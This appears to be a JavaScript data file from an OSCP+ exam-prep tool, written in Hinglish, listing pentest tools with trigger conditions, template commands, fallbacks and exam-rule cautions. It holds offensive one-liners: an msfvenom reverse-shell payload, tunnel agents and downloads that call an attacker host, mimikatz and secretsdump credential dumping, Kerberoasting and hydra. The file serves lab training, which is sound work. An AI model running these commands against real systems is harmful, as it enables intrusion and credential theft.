 {keys:['nxc','netexec'],name:'NetExec / nxc',version:'1.5.1',verified:'2026-09-16',note:'Stable release hai. 1.5.1 se neeche ke versions par spider_plus mat use karo; core workflows ko iski zaroorat nahi hai.'},
 {keys:['bloodhound'],name:'BloodHound CE',version:'upstream stable 9.7.1 / Kali rolling 9.7.0~rc4',verified:'2026-09-23',note:'Upstream CE aur Kali packaging alag hain. Installed local workflow ko authority samjho aur sirf naya version dekh kar known-good exam stack upgrade mat karo.'},
 {keys:['bloodhound-ce-python'],name:'BloodHound CE Python collector',version:'1.9.1',verified:'2026-08-31',note:'CE-specific collector hai; isse legacy bloodhound-python mat samjho.'},
{keys:['rusthound-ce'],name:'RustHound-CE',version:'local -V/-h',verified:'2026-09-12',note:'Cross-platform BloodHound CE collector hai; foothold ke hisaab se SharpHound ya bloodhound-ce-python ke badle use karo.'},
 {keys:['certipy','certipy-ad'],name:'Certipy AD',version:'5.1.0',verified:'2026-09-16',note:'Current stable command family hai; installed certipy ka -h/-v hi final sach hai.'},
 {keys:['ligolo-proxy','ligolo-agent'],name:'Ligolo-ng',version:'0.9.1',verified:'2026-09-16',note:'Certificate fingerprint validation pehle rakho; ignore-cert sirf debug ke liye fallback hai.'},
 {keys:['impacket','impacket-psexec'],name:'Impacket',version:'0.13.1',verified:'2026-09-16',note:'Stable release hai. Kali impacket-* wrappers use karo; GetUserSPNs -no-rc4 AES fallback hai aur dpapidump privileged/late-stage hai.'},
 {keys:['evil-winrm'],name:'Evil-WinRM',version:'3.9',verified:'2026-05-25',note:'OffSec FAQ ke hisaab se PowerShell Core/PSSession interactive shell gina jata hai.'},
 {keys:['xfreerdp','xfreerdp3'],name:'FreeRDP',version:'3.30.0',verified:'2026-08-25',note:'Kali FreeRDP 3.30.0 hai; xfreerdp3 transitional binary ho sakta hai.'},
 {keys:['chisel'],name:'Chisel',version:'1.12.0',verified:'2026-08-25',note:'Kali common binaries abhi 1.12.0-rc3 dikhate hain.'},
 {keys:['enum4linux-ng'],name:'enum4linux-ng',version:'1.3.10',verified:'2026-09-06',note:'Current Kali package hai; legacy wrapper ke badle structured -oA output rakho.'},
 {keys:['smbmap'],name:'SMBMap',version:'1.10.7',verified:'2026-09-06',note:'Share permissions/content ke liye use karo; access smbclient se validate karo.'},
 {keys:['bloodyAD'],name:'BloodyAD',version:'2.5.5',verified:'2026-09-06',note:'Conditional ACL helper hai: sabse kam, wapas ho sakne wale changes se pehle read/backup karo.'}
];
const FALLBACK_LADDERS=[
 ['SMB auth / shares','nxc smb → smbclient → rpcclient / Impacket','Authentication ko authorization se alag rakho.'],
 ['WinRM','nxc winrm → evil-winrm → PowerShell remoting / evil-winrm-py','Creds kahin aur chalte hain to remote-management authorization check karo.'],
 ['RDP','nxc rdp → xfreerdp / xfreerdp3','Validation failure aur GUI logon authorization alag sawaal hain.'],
 ['LDAP','nxc ldap → ldapsearch → targeted Impacket/PowerView query','Pehle DNS/base DN/auth context theek karo.'],
 ['Kerberos','Impacket → Rubeus from Windows context → DNS/time/KDC checks','Clock/DNS failures environment ki failures hain — inse attack-path galat sabit nahi hota.'],
 ['Web content','feroxbuster → ffuf/gobuster → curl/manual source/robots','Ek discovery tool ko application evidence mitaane mat do.'],
 ['Pivot','Ligolo-ng → Chisel → SSH forwarding → Socat for one TCP path','Pehle pivot-host reachability aur route prove karo.'],
 ['File transfer','Python HTTP server → curl/wget → WinRM transfer','Payloads badalne se pehle network reachability prove karo.']
];

/* Curated for exam-day questions, not for collecting tools. Commands are
   conservative starting points; placeholders must be replaced. */
const ta=(id,name,category,tier,trigger,command,fallback,rule='')=>({id,name,category,tier,trigger,command,fallback,rule});
const TOOL_ARSENAL=[
 ta('nmap','Nmap','Discovery','core','Har target par: pehle TCP/UDP surface pata karo, phir focused scripts/versioning chalao.','sudo nmap -Pn -n -p- --min-rate 1000 -oA scans/tcp-all $IP\nsudo nmap -Pn -n -sC -sV -p $PORTS -oA scans/tcp-detail $IP','VPN/route ko ping, ip route aur tcpdump se verify karo; aggressive timing ke bina chhota port set dobara try karo.'),
 ta('autorecon','AutoRecon','Discovery','conditional','Manual high-signal enumeration shuru hone ke baad background coverage ke liye.','sudo autorecon $IP --single-target --output scans/autorecon','Nmap + explicit service commands. Aur scans chalane se pehle har result padho.','Sirf allowed-style enumeration; iske configured scanners inspect karo aur automation ko khud exploitation chunne mat do.'),
 ta('tcpdump','tcpdump','Discovery','core','Service, callback ya tunnel umeed se alag behave kar raha hai.','sudo tcpdump -ni tun0 host $IP','Wireshark ya tshark. Confirm karo ki packets ja rahe hain, wapas aa rahe hain, aur sahi interface use ho raha hai.'),
 ta('wireshark','Wireshark / tshark','Discovery','core','Protocol detail matter karti hai: redirects, retransmits, DNS, SMB, Kerberos ya callbacks.','tshark -ni tun0 -f "host $IP"','Fast CLI proof ke liye tcpdump.'),
 ta('masscan','Masscan','Discovery','conditional','Sirf bade approved range ke liye, jab wajah saaf ho aur Nmap timing bottleneck ban raha ho.','sudo masscan $CIDR -p1-65535 --rate 1000 -oL scans/masscan.txt','Nmap full-port scan. Har reported port Nmap se validate karo.','High-speed discovery ko vulnerability scan mat samjho; rate/scope conservative rakho.'),

 ta('curl','curl','Web','core','Raw responses, methods, headers, cookies, redirects aur APIs inspect karo.','curl -iskL --path-as-is http://$IP/','Burp Community repeater, wget ya browser.'),
 ta('openssl','OpenSSL s_client','Web','core','TLS certificate names, SNI ya raw TLS service ki validation chahiye.','openssl s_client -connect $IP:443 -servername $HOST </dev/null','Nmap ssl-cert/ssl-enum-ciphers ya curl -vk.'),
 ta('whatweb','WhatWeb','Web','core','Content discovery se pehle fast technology fingerprint.','whatweb -a 3 http://$IP | tee scans/whatweb.txt','curl headers/source + browser devtools.'),
 ta('feroxbuster','Feroxbuster','Web','core','Recursive web content discovery, khaas kar nested applications ke liye.','feroxbuster -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,asp,aspx,jsp,html,txt,bak -o scans/ferox.txt','ffuf ya Gobuster; robots.txt, sitemap.xml aur source manually inspect karo.'),
 ta('ffuf','FFUF','Web','core','Precise response filters ke saath content, vhost, parameter ya value fuzzing.','ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -ac -of md -o scans/ffuf.md','Feroxbuster, Gobuster ya wfuzz. Pehle wildcard/soft-404 behavior calibrate karo.'),
 ta('gobuster','Gobuster','Web','core','Predictable output ke saath simple directory, DNS ya vhost enumeration.','gobuster dir -u http://$IP/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html -o scans/gobuster.txt','Feroxbuster ya FFUF.'),
 ta('arjun','Arjun','Web','conditional','Dynamic endpoint chal raha hai, lekin parameter names pata nahi hain.','arjun -u http://$IP/endpoint -oT scans/arjun.txt','FFUF parameter-name wordlist, source review aur Burp requests.','Sirf parameter discovery; har result manually validate karo.'),
 ta('nikto','Nikto','Web','core','Manual fingerprinting ke baad fast web-server misconfiguration/default-file sweep.','nikto -h http://$IP -output scans/nikto.txt','Nmap HTTP NSE, curl aur content discovery.','OffSec ne Nikto ko allowed example me saaf likha hai; phir bhi plugins/output inspect karo aur manually validate karo.'),
 ta('wpscan','WPScan','Web','conditional','WordPress confirm hai aur versions/users/plugins enumerate karne hain.','wpscan --url http://$HOST/ --enumerate u,ap,at --plugins-detection mixed -o scans/wpscan.txt','Manual wp-content/wp-json inspection, curl aur searchsploit.','Rule/scope ka saaf faisla hue bina password-attack ya automatic exploitation features mat use karo.'),
 ta('burp','Burp Suite Community','Web','core','Manual request editing, replay, encoding, session aur authorization testing.','burpsuite','curl ya Caido tabhi, jab edition/features current exam rules ke hisaab se hon.','Burp Free/Community use karo. Current guide me Burp Pro mana hai.'),
 ta('git-dumper','git-dumper','Web','sensitive','/.git/HEAD ya Git objects exposed hain AUR is target ko compromise karne ke liye source reconstruct karna zaroori hai.','git-dumper http://$IP/.git/ loot/git-repo','Pehle curl se exposure confirm karo; sirf zaroori cheez inspect karo, phir objective ke baad local recovered copy delete karo.','Current OSCP+ guidance me exam files/apps/source locally download karna mana hai, jab tak target compromise karne ke liye zaroori na ho.'),
 ta('davtest','davtest / cadaver','Web','conditional','WebDAV methods ya DAV headers exposed hain.','davtest -url http://$IP/\ncadaver http://$IP/','curl -X OPTIONS/PUT/MOVE aur manual verification.'),
 ta('cewl','CeWL','Web','conditional','Target-specific words chhoti, justified wordlist ko behtar karenge.','cewl -d 2 -m 5 -w loot/cewl.txt http://$IP/','Names, source, docs aur metadata se words manually banao.','Wordlist banana accounts brute-force karne ki permission nahi hai.'),
 ta('jwt-tool','jwt_tool','Web','conditional','JWT hai aur claims/algorithm/key handling ki manual validation chahiye.','python3 jwt_tool.py $TOKEN -t http://$IP/api -rh "Authorization: Bearer $TOKEN"','base64url se locally decode karo; Burp Community me edit/replay karo.','Automated attack modes mat chalao; ek exact verification flaw manually prove karo.'),

 ta('nxc','NetExec / nxc','SMB aur Auth','core','Admin rights assume kiye bina credentials validate karo aur protocol-specific access enumerate karo.','nxc smb $IP -u "$USER" -p "$PASS" --shares','SMB ke liye smbclient/rpcclient; exact protocol ke liye native/Impacket client.'),
 ta('smbclient','smbclient','SMB aur Auth','core','SMB shares se files list, browse aur transfer karo.','smbclient -L //$IP/ -N\nsmbclient //$IP/$SHARE -U "$DOMAIN/$USER"  # password prompt aayega','smbmap, mount.cifs ya NetExec.'),
 ta('smbclient-ng','smbclient-ng','SMB aur Auth','conditional','Readable share bada/deep hai to faster interactive tree/recursive retrieval se time bachega.','smbclient-ng -h','smbclient recurse/prompt off/mget, smbmap, NetExec ya Impacket smbclient.','Pehle -h se installed command name/syntax confirm karo; sirf already-authorized shares par use karo aur sirf objective ke liye zaroori files download karo.'),
 ta('smbmap','SMBMap','SMB aur Auth','core','Share permissions jaldi map karo aur accessible share recursively inspect karo.','smbmap -H $IP -u "$USER" -p "$PASS" -d "$DOMAIN"','smbclient + rpcclient.'),
 ta('enum4linux-ng','enum4linux-ng','SMB aur Auth','core','Structured output ke saath null/guest/credentialed SMB-RPC enumeration.','enum4linux-ng -A $IP -oA scans/enum4linux-ng','smbclient, rpcclient, NetExec aur ldapsearch.'),
 ta('rpcclient','rpcclient','SMB aur Auth','core','Manual RPC users, groups, policy, SIDs aur domain information.','rpcclient -U "$DOMAIN/$USER%$PASS" $IP','enum4linux-ng ya NetExec; failure kahan hai, ye pakadne ke liye ek baar me ek query chalao.'),
 ta('manspider','MANSPIDER','SMB aur Auth','conditional','Kai readable shares par secrets ke liye filename/content triage chahiye.','manspider $IP -u "$USER" -p "$PASS" -d "$DOMAIN" -f passw user config xml ini txt','smbclient recursive listing/download aur local rg search.','Hosts, shares, patterns aur output limited rakho; hits manually review karo.'),

 ta('ldapsearch','ldapsearch','Active Directory','core','Naming contexts pata karo ya exact LDAP object/attribute queries chalao.','ldapsearch -x -H ldap://$DC_IP -s base namingContexts\nldapsearch -x -H ldap://$DC_IP -D "$USER@$DOMAIN" -W -b "$BASE_DN" "(objectClass=user)" sAMAccountName','NetExec LDAP, ldeep ya PowerView.'),
 ta('ldeep','ldeep','Active Directory','conditional','Credentialed LDAP enumeration ke liye readable, focused output rakho.','ldeep ldap -u "$USER" -p "$PASS" -d "$DOMAIN" -s ldap://$DC_IP users','ldapsearch ya NetExec LDAP; installed ldeep ki help dekh lo, kyunki syntax badal sakta hai.'),
 ta('username-anarchy','Username Anarchy','Active Directory','conditional','Asli employee/full names pata hain, lekin domain username ka pattern nahi pata.','./username-anarchy --input-file names.txt > username_candidates.txt','Pehle built-in AD username generator use karo; zaroorat pade to kuch first.last / flast / firstl forms manually banao, phir sabse chhoti list Kerberos/LDAP/RPC se validate karo.','Generation offline aur safe hai; validation se accounts par asar pad sakta hai. Candidate list evidence-based rakho aur kisi bhi password testing se pehle lockout policy review karo.'),
 ta('kerbrute','Kerbrute','Active Directory','sensitive','Known user list validate karo ya policy review ke baad dhyaan se ek password test karo.','kerbrute userenum -d $DOMAIN users.txt --dc $DC_IP -o loot/valid-users.txt','GetNPUsers/LDAP/RPC enumeration.','Failed pre-authentication se accounts lock ho sakte hain. Policy review karo, chhoti lists use karo, aur bina control ke spraying mat karo.'),
 ta('bloodhound','BloodHound CE + collector','Active Directory','core','Domain credentials milne ke baad relationships map karo; nayi identity mile to dobara collect karo.','bloodhound-ce-python -d $DOMAIN -u "$USER" -p "$PASS" -ns $DC_IP -c All --zip\nsudo bloodhound-start','Collector ke alternative: RustHound-CE ya SharpHound; manual validation ke liye ldapsearch/PowerView/manual ACL checks.','Graph edge hypothesis hai; exact ACE, object, prerequisite aur action validate karo.'),
 ta('certipy','Certipy-AD','Active Directory','conditional','AD CS hai, ya certificate services/templates hone ka shak hai.','certipy find -u "$USER@$DOMAIN" -p "$PASS" -dc-ip $DC_IP -enabled -vulnerable -stdout','certutil/PowerView/manual LDAP template aur CA checks.','Koi change/request karne se pehle enrollment rights aur exact CA/template settings prove karo.'),
 ta('impacket-kerberos','Impacket Kerberos helpers','Active Directory','core','Exact prerequisites ke saath AS-REP, Kerberoast, tickets, S4U ya ticket conversion.','impacket-GetNPUsers "$DOMAIN/" -dc-ip $DC_IP -usersfile users.txt -no-pass\nimpacket-GetUserSPNs "$DOMAIN/$USER" -dc-ip $DC_IP -request  # password prompt aayega','Windows se Rubeus; tools badalne se pehle DNS/time/domain format theek karo.'),
 ta('impacket-remote','Impacket remote access','Active Directory','core','Administrative-capable credentials ke liye documented remote shell method rakho.','impacket-wmiexec "$DOMAIN/$USER@$IP"  # password prompt aayega','psexec, smbexec, atexec, evil-winrm ya native PowerShell remoting.'),
 ta('impacket-secretsdump','Impacket secretsdump','Active Directory','conditional','Local admin/DC-equivalent access ya offline SAM/SYSTEM hives prove ho chuke hain.','impacket-secretsdump -sam SAM -system SYSTEM LOCAL','reg save + secretsdump, Mimikatz ya manual DPAPI path.','Zaroori privilege prove karne ke baad hi use karo aur likho ki kya access kiya.'),
 ta('impacket-smbclient','Impacket SMB client','Active Directory','conditional','Samba smbclient behavior alag hai, Kerberos/DFS matter karta hai, ya recursive retrieval justified hai.','impacket-smbclient "$DOMAIN/$USER@$IP"  # password prompt aayega','smbclient, smbmap ya NetExec share enumeration.','Pehle list karo. Sirf objective ke liye zaroori files download karo; current 0.13.1 improved listings, DFS support aur recursive rget deta hai.'),
 ta('impacket-dpapidump','Impacket dpapidump','Active Directory','conditional','Remote administrative/SYSTEM-equivalent access prove ho chuka hai aur path ke liye DPAPI user material ya SCCM client secrets zaroori hain.','impacket-dpapidump -creds -dc-ip "$DC_IP" "$DOMAIN/$USER@$TARGET_HOST"  # password prompt aayega','Manual DPAPI collection/decryption, secretsdump, Mimikatz ya application-specific config.','Privileged, remote aur late-stage hai. Collection ek target/purpose tak limited rakho; -sccm alag explicit action hai, default nahi.'),
 ta('bloodyad','BloodyAD','Active Directory','conditional','Validated LDAP ACL edge ke liye focused read/write action rakho.','bloodyAD -d $DOMAIN --host $DC_FQDN -u "$USER" -p "$PASS" get writable','Impacket dacledit/owneredit, PowerView ya ldapmodify.','Pehle padho, original state backup karo, minimum change karo, aur rollback bacha ke rakho.'),
 ta('targetedkerberoast','targetedKerberoast','Active Directory','conditional','Tum target user par SPN likh sakte ho aur reversible Kerberoast path chahiye.','python3 targetedKerberoast.py -d $DOMAIN -u "$USER" -p "$PASS" --dc-ip $DC_IP --request-user $TARGET_USER','SPN write validate karne ke liye BloodyAD/PowerView; original SPN restore karo.','Proven write edge chahiye. Badle hue attributes ka backup rakho aur baad me restore karo.'),
 ta('pywhisker','pyWhisker','Active Directory','conditional','Validated write edge KeyCredentialLink / shadow credentials deta hai.','python3 pywhisker.py -d $DOMAIN -u "$USER" -p "$PASS" --target "$TARGET" --action list','Certipy shadow ya manual LDAP read/backup.','Change se pehle list banao aur backup rakho; exact PKINIT/Key Trust prerequisites hone chahiye.'),
 ta('powerview','PowerView','Active Directory','core','Windows-side AD users, groups, sessions, ACLs aur object validation.','Import-Module .\\PowerView.ps1; Get-DomainUser -Identity $env:USERNAME','LDAP, NetExec aur BloodHound.'),
 ta('rubeus','Rubeus','Active Directory','core','Windows-side Kerberos ticket inventory, roasting, TGT requests, ticket injection aur delegation validation, jab useful context Windows foothold par ho.','klist\n.\\Rubeus.exe triage','Exact NTLM/AES/ticket/password/delegation paths ke liye Rubeus material router use karo; Kali se Impacket aam taur par cleaner hai. Tools badalne se pehle DNS/time/FQDN theek karo.','OffSec FAQ me Rubeus allowed example me saaf likha hai; exact feature/action phir bhi current exam restrictions ke hisaab se hona chahiye.'),
 ta('responder','Responder analyze mode','Active Directory','sensitive','Bina answer ya poisoning kiye name-resolution traffic observe karo.','sudo responder -I tun0 -A','Passive observation ke liye tcpdump/Wireshark.','Poisoning aur spoofing saaf mana hain. Sirf analyze mode chalana active responses ki permission nahi hai.'),
 ta('coercer','Coercer / PetitPotam family','Active Directory','sensitive','Sirf exact coercion/relay hypothesis aur rule review ke baad.','coercer -h','Manual RPC exposure checks aur architecture review.','Coercion/relay workflows rule boundaries cross kar sakte hain; default me mat chalao, aur spoofing/poisoning bilkul mat karo.'),

 ta('evil-winrm','Evil-WinRM','Remote Access','core','WinRM credentials valid hain aur user remote management ke liye authorized hai.','evil-winrm -i $IP -u "$USER" -p "$PASS"','PowerShell Core/PSSession, NetExec WinRM validation ya admin ho to WMI/SMB execution.'),
 ta('freerdp','FreeRDP','Remote Access','core','RDP reachable hai aur GUI logon rights validate karne hain.','xfreerdp /v:$IP /u:"$DOMAIN\\$USER" /p:"$PASS" /cert:ignore +clipboard','xfreerdp3 ya rdesktop; valid auth ko logon authorization se alag samjho.'),
 ta('ssh','OpenSSH','Remote Access','core','SSH credentials/key ya forwarding capability hai.','ssh -i id_rsa -o IdentitiesOnly=yes $USER@$IP','Password auth, ProxyJump ya Windows par plink.'),

 ta('dns','dig / dnsrecon','Services','core','DNS/53 open hai ya domain/vhost discovery records par depend karti hai.','dig @$IP $DOMAIN ANY\ndig @$IP $DOMAIN AXFR','host/nslookup aur Nmap DNS scripts.'),
 ta('snmp','snmpwalk / onesixtyone','Services','core','UDP/161 open hai ya SNMP ka shak hai.','onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt $IP\nsnmpwalk -v2c -c public $IP 1','snmp-check ya targeted OID queries.'),
 ta('nfs','showmount / rpcinfo','Services','core','RPC/NFS ports open hain.','rpcinfo -p $IP\nshowmount -e $IP','Nmap nfs-* scripts; pehle read-only mount karo.'),
 ta('smtp','smtp-user-enum / swaks','Services','conditional','SMTP banner/capabilities user enumeration ya mail relay/functionality testing ki taraf ishara karte hain.','smtp-user-enum -M VRFY -U users.txt -t $IP\nswaks --to user@$DOMAIN --server $IP','telnet/nc manual SMTP dialogue aur Nmap smtp-* scripts.','Recipient list aur actions scope me rakho; external mail mat bhejo.'),
 ta('ftp','FTP / lftp','Services','core','FTP open hai: anonymous, permissions, passive mode aur exposed files test karo.','ftp $IP\nlftp -u anonymous,anonymous $IP','curl ftp://$IP/ ya Nmap ftp-* scripts.'),
 ta('redis','redis-cli','Services','conditional','Redis locally/remotely exposed hai; authentication/config dhyaan se test karo.','redis-cli -h $IP -p 6379 INFO','nc/manual RESP aur Nmap redis-info.','Jab tak specific primitive aur rollback samajh na aaye, persistence/config mat likho.'),
 ta('mysql','MySQL / MariaDB client','Services','core','3306 open hai ya DB credentials mile hain.','mysql -h $IP -u "$USER" -p','Nmap mysql-* scripts ya application config/source review.'),
 ta('postgres','psql','Services','core','5432 open hai ya PostgreSQL credentials mile hain.','PGPASSWORD="$PASS" psql -h $IP -U "$USER" -d postgres','Nmap pgsql-brute sirf policy/scope dekh kar chalao; application config inspect karo.'),
 ta('mssql','Impacket mssqlclient','Services','core','1433 open hai ya SQL Server credentials mile hain; Windows auth/context matter karta hai.','impacket-mssqlclient "$DOMAIN/$USER@$IP" -windows-auth  # password prompt aayega','sqsh/sqlcmd ya NetExec MSSQL.'),
 ta('mongo','mongosh','Services','conditional','MongoDB reachable hai ya credentials/config mile hain.','mongosh --host "$IP" -u "$USER" --authenticationDatabase admin -p  # password prompt aayega','mongo legacy client, curl sirf HTTP status endpoints ke liye, ya application connection strings.'),
 ta('oracle','ODAT / sqlplus','Services','conditional','Oracle listener/database confirm hai.','odat.py sidguesser -s $IP -p 1521','tnscmd10g, sqlplus aur Nmap oracle-* scripts.','Enumeration se shuru karo; broad password guessing aur unsafe modules mat chalao.'),
 ta('grpcurl','grpcurl','Services','conditional','HTTP/2 ya gRPC confirm hai; reflection/protos callable methods expose kar sakte hain.','grpcurl -plaintext $IP:$PORT list','Known proto ke saath Burp/curl ya application source review.'),

 ta('searchsploit','SearchSploit','Exploit Research','core','Precise product/version/component pata hai.','searchsploit -w "$PRODUCT $VERSION"\nsearchsploit -m $EDB_ID','Exploit-DB/GitHub/vendor advisory search; source URL aur original hash bacha ke rakho.'),
 ta('msfvenom','msfvenom','Exploit Research','core','Documented command aur sahi architecture/format ke saath payload generate karo.','msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f exe -o shell.exe','Justified context ke liye manual shellcode/compiler ya Nishang/powercat.','msfvenom saare targets par allowed hai; Meterpreter sirf selected Metasploit target par allowed hai.'),
 ta('metasploit','Metasploit Framework','Exploit Research','sensitive','Sirf tab, jab Metasploit ko jaan-boojh kar ek selected target par lock kar diya ho.','msfconsole -q','Manual PoC, searchsploit aur normal listener.','Sirf ek target; lock tab bhi shuru hota hai jab use/check fail ho. Metasploit se kabhi pivot mat karo. Multi/handler broadly allowed hai, lekin Meterpreter nahi.'),
 ta('gdb','GDB / checksec','Exploit Research','conditional','Local binary, crash ya custom program ke liye architecture/protection/debug analysis chahiye.','file ./binary; checksec --file=./binary; gdb -q ./binary','readelf, objdump, strings, ldd, strace aur ltrace.'),

 ta('hashid','hashid / hash-identifier','Credentials','core','Cracking mode chunne se pehle unknown hash pehchano.','hashid -m hashes.txt','hash-identifier + contextual length/prefix analysis.'),
 ta('hashcat','Hashcat','Credentials','core','Recoverable offline hash aur sahi mode pata hai.','hashcat -m $MODE hashes.txt /usr/share/wordlists/rockyou.txt --status','John the Ripper; ek known sample se parsing/mode confirm karo.'),
 ta('john','John + *2john','Credentials','core','Archives, SSH keys, KeePass, Office, PDFs ya Unix hashes convert aur crack karo.','zip2john archive.zip > hash.txt; john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt','Conversion ke baad Hashcat; verify karne ke liye john --show use karo.'),
 ta('hydra','Hydra / Medusa','Credentials','sensitive','Policy/lockout review ke baad chhota, justified online credential test.','hydra -l "$USER" -P shortlist.txt -t 2 -f $IP ssh','Manual login, NetExec protocol auth ya precise AD case ke liye Kerbrute.','Online failures se accounts lock ho sakte hain ya services unstable ho sakti hain. Pehle credential reuse aur chhoti lists rakho.'),

 ta('linpeas','LinPEAS','Linux PrivEsc','core','Linux shell ke baad: review ke liye saved broad enumeration.','./linpeas.sh -a | tee linpeas.txt','lse.sh, LinEnum aur manual checks. Saved output padho; colors proof nahi hain.'),
 ta('pspy','pspy','Linux PrivEsc','core','Bina root ke processes/cron/jobs observe karo, khaas kar writable dependencies.','./pspy64 -pf -i 1000 | tee pspy.txt','ps --forest loops, systemctl list-timers, cron files aur inotify tools.'),
 ta('lse','Linux Smart Enumeration / lse.sh','Linux PrivEsc','core','Quieter second opinion chahiye ya LinPEAS available nahi hai.','./lse.sh -l 2 | tee lse.txt','Manual sudo/SUID/capabilities/services/cron/container checks.'),
 ta('les','Linux Exploit Suggester','Linux PrivEsc','last','Manual configuration paths khatm ho gaye hain aur exact kernel/package data pata hai.','./linux-exploit-suggester.sh | tee les.txt','Vendor security tracker, package revision aur manual prerequisite checks.','Suggestions hypotheses hain. Kernel exploits crash-prone hain aur last resort hain.'),
 ta('gtfobins','GTFOBins + manual inspection','Linux PrivEsc','core','sudo -l, SUID/SGID, capabilities ya writable privileged execution — inme se kuch mila hai.','sudo -l; find / -perm -4000 -type f 2>/dev/null; getcap -r / 2>/dev/null','man pages, strings/strace/ltrace aur local documentation.','Exact permission/context match karo; GTFOBins entries automatic vulnerabilities nahi hain.'),

 ta('privesccheck','PrivescCheck','Windows PrivEsc','core','Pehla Windows post-shell automated pass; output save karke padho.','Import-Module .\\PrivescCheck.ps1; Invoke-PrivescCheck | Tee-Object privesccheck.txt','winPEAS + manual privileges/services/tasks/registry checks.'),
 ta('winpeas','winPEAS','Windows PrivEsc','core','Baseline ke baad broad Windows enumeration; output bacha ke rakho.','.\\winPEASx64.exe | Tee-Object winpeas.txt','PrivescCheck, Seatbelt aur manual validation.'),
 ta('seatbelt','Seatbelt','Windows PrivEsc','core','Complementary host/user/config/credential collection.','.\\Seatbelt.exe -group=all > seatbelt.txt','SharpUp/PowerUp aur native PowerShell/WMI queries.'),
 ta('sharpup','SharpUp / PowerUp','Windows PrivEsc','core','Focused service, path, installer, autorun aur configuration checks.','.\\SharpUp.exe audit\nImport-Module .\\PowerUp.ps1; Invoke-AllChecks','sc.exe, Get-CimInstance, icacls aur registry queries.'),
 ta('accesschk','AccessChk / Sysinternals','Windows PrivEsc','core','Service, binary, directory, registry key ya process par exact permissions confirm karo.','.\\accesschk64.exe -accepteula -uwcqv "$USER" *','icacls, sc.exe sdshow, Get-Acl aur whoami /priv.'),
 ta('sysinternals','Procmon / Process Explorer / TCPView','Windows PrivEsc','conditional','GUI access hai aur runtime file/registry/process/listener behavior map karna hai.','procmon.exe /AcceptEula','Process Monitor filters, tasklist /svc, netstat -ano aur Get-Process/Get-NetTCPConnection.'),
 ta('watson','Watson','Windows PrivEsc','last','Configuration paths khatm hone ke baad build/patch triage.','.\\Watson.exe | Tee-Object watson.txt','systeminfo/hotfix queries + manual advisory prerequisite validation.','Patch suggestions proof nahi hain; kernel/driver paths last resort hain.'),
 ta('mimikatz','Mimikatz','Windows PrivEsc','conditional','Privilege aur credential context prove ho chuka hai; specific local credential material chahiye.','.\\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit','SharpDPAPI, cmdkey, vaultcmd, DPAPI files ya secretsdump.','OffSec ki allowed list me Mimikatz hai, lekin sirf zaroori scoped material access karo aur privilege likh kar rakho.'),
 ta('sharpdpapi','SharpDPAPI','Windows PrivEsc','conditional','DPAPI blobs/credentials mile hain aur zaroori user/domain key context hai.','.\\SharpDPAPI.exe credentials','Mimikatz dpapi, browser/file inspection aur masterkey validation.'),

 ta('ligolo','Ligolo-ng','Pivoting','core','Foothold internal subnet tak pahunchta hai jahan tak Kali ka route nahi hai.','sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601\n.\\agent.exe -connect $LHOST:11601 -accept-fingerprint $FINGERPRINT','Chisel ya SSH forwarding. Routes add karne se pehle pivot-host reachability prove karo.'),
 ta('chisel','Chisel','Pivoting','core','SOCKS ya single reverse tunnel chahiye aur Ligolo suitable nahi hai.','chisel server --reverse --port 8000\nchisel client $LHOST:8000 R:socks','SSH -D/-L/-R ya Socat.'),
 ta('ssh-forward','SSH forwarding / ProxyJump','Pivoting','core','SSH access hai aur stable native forwarding kaafi hai.','ssh -N -D 1080 $USER@$PIVOT\nssh -J $USER@$PIVOT $USER@$INTERNAL','Chisel/Ligolo; ek service ke liye -L aur reverse reachability ke liye -R use karo.'),
 ta('proxychains','proxychains4','Pivoting','core','SOCKS proxy hai aur TCP client ko usi se guzarna hai.','proxychains4 -q nmap -sT -Pn -n -p $PORTS $INTERNAL_IP','Tool-native proxy support ya Ligolo TUN routing use karo. Ordinary SOCKS se SYN/UDP nahi hota.'),
 ta('socat','Socat','Pivoting','core','Ek TCP/UDP relay, listener ya PTY chahiye.','socat TCP-LISTEN:$LPORT,fork,reuseaddr TCP:$INTERNAL_IP:$RPORT','ncat, SSH forwarding ya Chisel.'),

 ta('http-transfer','Python HTTP / uploadserver','File Transfer','core','Tools serve karo ya HTTP par zaroori file receive karo.','python3 -m http.server 8000 --directory tools\npython3 -m uploadserver 8000','curl/wget/IWR, SMB ya SCP. Jahan ho sake, sirf intended interface par bind karo.'),
 ta('smbserver','Impacket smbserver','File Transfer','core','Windows attacker SMB tak pahunch sakta hai aur HTTP blocked/awkward hai.','sudo impacket-smbserver share $(pwd) -smb2support','WebDAV, HTTP ya Evil-WinRM upload/download.'),
 ta('native-transfer','Native curl/wget/IWR/certutil','File Transfer','core','Dusra tool add karne se pehle target-native download methods use karo.','curl http://$LHOST:8000/file -o file\nwget http://$LHOST:8000/file\nInvoke-WebRequest http://$LHOST:8000/file -OutFile file','certutil -urlcache, bitsadmin, PowerShell byte arrays ya SMB.'),
 ta('scp','scp / sftp','File Transfer','core','SSH available hai aur encrypted transfer sabse simple hai.','scp ./file $USER@$IP:/tmp/file','sftp, rsync-over-SSH ya HTTP.'),

 ta('shell-upgrade','script / Python PTY','Shell Handling','core','Unix reverse shell me job control, TTY ya sane terminal behavior nahi hai.','python3 -c "import pty; pty.spawn(\'/bin/bash\')"\nscript -qc /bin/bash /dev/null','socat PTY, listener par rlwrap, phir stty rows/cols.'),
 ta('listeners','rlwrap / nc / ncat','Shell Handling','core','Predictable logging/line editing ke saath basic callback receive karo.','rlwrap -cAr nc -lvnp $LPORT\nrlwrap -cAr ncat -lvnp $LPORT --keep-open','socat ya allowed multi/handler, non-selected targets par bina Meterpreter ke.')
];

const BEST_TOOL_IDS=new Set([
 'nmap','curl','feroxbuster','ffuf','burp','nxc','smbclient','rpcclient',
 'ldapsearch','bloodhound','certipy','impacket-kerberos','impacket-remote','evil-winrm',
 'searchsploit','msfvenom','hashcat','john','linpeas','pspy','privesccheck','winpeas',
 'seatbelt','ligolo','http-transfer','smbserver','shell-upgrade','listeners'
]);
